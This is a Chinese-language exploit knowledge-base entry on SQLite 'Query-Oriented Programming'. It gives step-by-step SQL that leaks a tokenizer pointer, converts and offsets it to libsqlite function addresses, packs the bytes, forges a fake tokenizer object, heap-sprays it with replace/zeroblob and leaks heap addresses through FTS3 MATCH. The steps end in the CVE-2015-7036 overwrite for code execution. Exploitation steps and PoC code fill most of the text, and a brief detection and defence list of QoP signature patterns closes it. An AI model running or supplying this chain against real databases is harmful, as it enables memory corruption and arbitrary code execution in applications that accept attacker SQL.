---
id: web-generic-sqli-sqlite-qop-query-oriented-programming-primitives
title: 面向查询编程（QoP）：纯 SQL 实现内存泄漏/64位指针解包/指针算术/打包（hex_map）/伪造 tokenizer 对象/堆喷（replace+zeroblob）/FTS3 MATCH 堆泄漏
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-qop-query-oriented-programming-primitives
tags:
- sqlite
- sqli
- qop
- exploit-primitive
- memory-leak
- heap-spray
- pointer
- fts3
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T04:03:03+08:00'
  notes: 已对照 content.md 与截图核对：le_leak/leak/u64_leak(139900814141664,图20)、u64_libsqlite_base=u64_leak-3164384(140713244319744,图21/22)、u64_simple_create=base+959524(图35)、hex_map Python 代码(图23)、char(0xFF)→C3BF(图24)、fake_tokenizer VIEW 与 telescope 结果(图27/28)、zeroblob 堆喷(图29/30)、FTS3 MATCH 堆泄漏 08C453FF88550000(图31)、bindptr 说明均一致；未本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-qop-query-oriented-programming-primitives/
draft: false
kb_aliases:
- Query-Oriented Programming
- QoP
- SQLite QoP
- SQL 内存泄漏
- u64_leak
- hex_map 指针打包
- zeroblob replace 堆喷
- FTS3 MATCH 堆泄漏
---

## 一句话结论

只用 SQL（不需要 JS/PHP 等宿主）就能把内存破坏利用所需的原语全部搭出来——原文称之为“面向查询编程（QoP）”：用 `hex(fts3_tokenizer('simple'))` 做二进制泄漏、用 `substr` 反转小端、用 `instr("0123456789ABCDEF", substr(…))` 加移位把十六进制转成 64 位整数（u64_leak）、做指针算术得基址、用预建 `hex_map` 表把整数“打包”回任意字节、拼出假 `sqlite3_tokenizer_module` 对象、`replace(hex(zeroblob(N)),"00",<对象>)` 堆喷、再用 FTS3 的 `MATCH` 做堆地址泄漏；所有中间结果存成 VIEW 当变量，链式拼接。

## 原理

- **QoP 概念**：SQL 是图灵完备的，原文用 SQL 内置函数构造 pwning 原语清单：内存泄漏 → 整数与 64 位指针互转 → 指针算法 → 内存中伪造复杂对象 → 堆喷射。中间结果存成 VIEW 充当“变量”，`SELECT ... FROM <view>` 当链接（原文：把查询存到有意义的 VIEW 下并链接起来）。
- **二进制泄漏（leak）**：`hex(fts3_tokenizer('simple'))` 返回 tokenizer 指针十六进制（如 `80A63DDB31560000`），小端；用 `SUBSTR((SELECT col FROM le_leak), -2, 2) || … -16,2` 逐 2 字符反转成 `00007F3D3254A8E0`。VIEW 写法：
  `CREATE VIEW le_leak AS SELECT hex(fts3_tokenizer("simple")) AS col;`
  `CREATE VIEW leak AS SELECT SUBSTR((SELECT col FROM le_leak), -2, 2) || … AS col;`
- **解包 64 位指针（u64_leak）**：用 `instr("0123456789ABCDEF", substr(hex_leak, -k, 1)) - 1` 得到每位十六进制值，再分别 `* (1 << 0) / (1 << 4) / … / (1 << 60)` 求和 → 整数（原文示例 `139900814141664`）。
- **指针算术**：`u64_libsqlite_base = u64_leak - 3164384`（原文偏移）；`u64_simple_create = u64_libsqlite_base + 959524`；同理 simple_destroy 等。
- **打包（p64）**：`char()` 不能编码任意字节（`char(0x41)='A'` 正常，但 `char(0xFF)`→ `hex` 是 `C3BF`，被按 Unicode 处理）。于是先建表 `hex_map (int INTEGER, val BLOB)`，把 0..255 映射为对应 1 字节 blob（用 Python 生成）；再用
  `CREATE VIEW p64_libsqlite_base AS SELECT cast( (SELECT val FROM hex_map WHERE int = (((SELECT col FROM u64_libsqlite_base) / (1 << 0)) % 256)) || … (1 << 56) ... ) as blob) as col;`
  依次取出 8 个字节拼成 BLOB。
- **伪造 tokenizer 对象**：`struct sqlite3_tokenizer_module { int iVersion; xCreate; xDestroy; xOpen; … }` 按布局拼：`x'4141414141414141' || p64_simple_create.col || p64_simple_destroy.col || x'4242424242424242'`（`CREATE VIEW fake_tokenizer AS SELECT … FROM p64_simple_create JOIN p64_simple_destroy;`）；gdb/pwndbg `telescope` 验证 0x7af868 处对象为 `AAAAAAAA`→simpleCreate→simpleDestroy→`BBBBBBBB`。
- **堆喷**：SQLite 没有 REPEAT()，用 `replace(hex(zeroblob(10000)), "00", <fake>` 把零 blob 的每个 `00` 换成假对象；`SELECT replace(hex(zeroblob(10000)), "00", x'4141414141414141' || p64_simple_create.col || p64_simple_destroy.col || x'4242424242424242') FROM …；` 堆上每 0x20 字节重复一次（对象 0x20 字节）。
- **堆泄漏**：`CREATE VIRTUAL TABLE vt USING FTS3(content TEXT); INSERT INTO vt values('some text'); SELECT hex(vt) FROM vt WHERE content MATCH 'text';` → `08C453FF88550000`（堆指针，小端，同样 substr 反转）。原文注：SQLite 3.20 的 bindptr 缓解了老式指针接口，PHP7 编译的较早版本可用；更新的版本可用 CVE-2019-8457（rtreenode OOB）替换。
- **完整利用顺序**：leak → 算基址 → 伪造/堆喷 → 覆盖 tokenizer（`fts3_tokenizer('simple', <假对象地址>)`）→ `CREATE VIRTUAL TABLE ... fts3` 触发（CVE-2015-7036）。

## 触发条件

- 攻击者可对目标 SQLite 执行任意 SQL（SQL 注入 / 被劫持的查询 / WebSQL / 控制 DB 文件等）。
- 目标 SQLite 版本允许 `fts3_tokenizer` 的 pointer 接口（或能用 CVE-2019-8457 等拿到泄漏）。
- SQLite 以可读写打开，且允许 FTS3 虚拟表/`zeroblob`/`replace` 等函数。
- 需已知目标 libsqlite 版本对应偏移（原文常量：u64_leak-3164384 → libsqlite_base；+959524 → simple_create 等）。

## 利用步骤

1. 泄漏：`SELECT hex(fts3_tokenizer('simple'))`（或先建 FTS3 表用 `SELECT hex(vt) FROM vt WHERE content MATCH '…'` 泄漏堆）。
2. 反转小端：`SUBSTR(hex_str, -2, 2) || …` 得地址字符串。
3. 转整数：instr("0123456789ABCDEF", …) 逐位 ×（1<<4k）求和（u64_leak）。
4. 指针算术：减偏移得 libsqlite 基址；加偏移得 simpleCreate/simpleDestroy 等函数地址。
5. 打包：`hex_map` 表把整数逐字节拼回 blob（p64_*）。
6. 伪造对象：拼接 iVersion/xCreate/xDestroy/xOpen 的 `fake_tokenizer` VIEW。
7. 堆喷：`replace(hex(zeroblob(N)), "00", fake)` 大量铺开对象，再借 FTS3 堆泄漏（或 CVE-2019-8457）得知落点。
8. `SELECT fts3_tokenizer('simple', <指向假 tokenizer 的 blob>)` 覆盖，再 `CREATE VIRTUAL TABLE ... USING fts3(...)` 触发 → 任意代码执行。

## PoC

```sql
-- 1) 二进制泄漏 + 小端反转
CREATE VIEW le_leak AS SELECT hex(fts3_tokenizer("simple")) AS col;
CREATE VIEW leak AS SELECT SUBSTR((SELECT col FROM le_leak), -2, 2) ||
  SUBSTR((SELECT col FROM le_leak), -4, 2) ||
  SUBSTR((SELECT col FROM le_leak), -6, 2) ||
  SUBSTR((SELECT col FROM le_leak), -8, 2) ||
  SUBSTR((SELECT col FROM le_leak), -10, 2) ||
  SUBSTR((SELECT col FROM le_leak), -12, 2) ||
  SUBSTR((SELECT col FROM le_leak), -14, 2) ||
  SUBSTR((SELECT col FROM le_leak), -16, 2) AS col;
SELECT col FROM leak;   -- 00007F3D3254A8E0

-- 2) 解包为 u64（u64_leak）
CREATE VIEW u64_leak AS SELECT (
  (SELECT ((instr("0123456789ABCDEF", substr((SELECT col FROM leak), -1, 1)) -1) * (1 << 0))) +
  (SELECT ((instr("0123456789ABCDEF", substr((SELECT col FROM leak), -2, 1)) -1) * (1 << 4))) +
  ... + (SELECT ((instr("0123456789ABCDEF", substr((SELECT col FROM leak), -16, 1)) -1) * (1 << 60)))
) AS col;
-- 139900814141664

-- 3) 指针算术
CREATE VIEW u64_libsqlite_base AS SELECT ((SELECT col FROM u64_leak) - (SELECT '3164384')) as col;
-- 140713244319744
CREATE VIEW u64_simple_create AS SELECT ((SELECT col FROM u64_libsqlite_base) + (SELECT '959524')) as col;

-- 4) 打包（hex_map 由 Python 预生成：int INTEGER -> val BLOB 单字节）
CREATE VIEW p64_libsqlite_base AS SELECT cast(
  (SELECT val FROM hex_map WHERE int = (((SELECT col FROM u64_libsqlite_base) / (1 << 0)) % 256)) ||
  (SELECT val FROM hex_map WHERE int = (((SELECT col FROM u64_libsqlite_base) / (1 << 8)) % 256)) ||
  ... (1 << 56) ...
) as blob) as col;
```

```sql
-- 5) 伪造 tokenizer 对象（struct sqlite3_tokenizer_module）
CREATE VIEW fake_tokenizer AS SELECT x'4141414141414141' ||
  p64_simple_create.col || p64_simple_destroy.col ||
  x'4242424242424242' FROM p64_simple_create JOIN p64_simple_destroy;

-- 6) 堆喷：zeroblob 填充零 -> 把每个 00 替换成假对象，每 0x20 字节重复
SELECT replace(hex(zeroblob(10000)), "00", x'4141414141414141' ||
  p64_simple_create.col || p64_simple_destroy.col ||
  x'4242424242424242') FROM p64_simple_create JOIN p64_simple_destroy;

-- 7) 堆泄漏：FTS3 MATCH 接口
CREATE VIRTUAL TABLE vt USING FTS3(content TEXT);
INSERT INTO vt values('some text');
SELECT hex(vt) FROM vt WHERE content MATCH 'text';   -- 08C453FF88550000
```

原文注：`char(0x41)`→`41` 可用，`char(0xFF)`→ `C3BF` 不可用（所以用 hex_map 而不是 char()）。未在本机复现。

## 变体与关联

- 漏洞入口：[[web-generic-sqli-sqlite-cve-2015-7036-fts3-tokenizer-pointer-leak-overwrite]]。
- 查询劫持（把 SQL 送进目标）：[[web-generic-sqli-sqlite-malicious-db-ddl-patch-view-query-hijack]]。
- 完整应用：[[web-generic-sqli-sqlite-qop-full-chain-php-password-stealer-c2]]、[[mobile-ios-addressbook-sqlitedb-replace-persistence-fts3-tokenizer]]。
- 变体：堆泄漏可用 CVE-2019-8457（rtreenode OOB）替代旧版指针接口。
- 原文工具：QOP.py（pwntools 风格生成 QoP 链的查询）。

## 检测与防御

- 升级 SQLite、限制 `fts3_tokenizer`/危险 SQL 函数、禁止不受信任 SQL。
- 监控 SQL 中出现 `fts3_tokenizer` 双参、`zeroblob`、`replace(hex(`、`instr("0123456789ABCDEF"`、`hex(vt) ... MATCH` 等 QoP 特征。
- 最小权限运行，限制作业进程可执行代码。
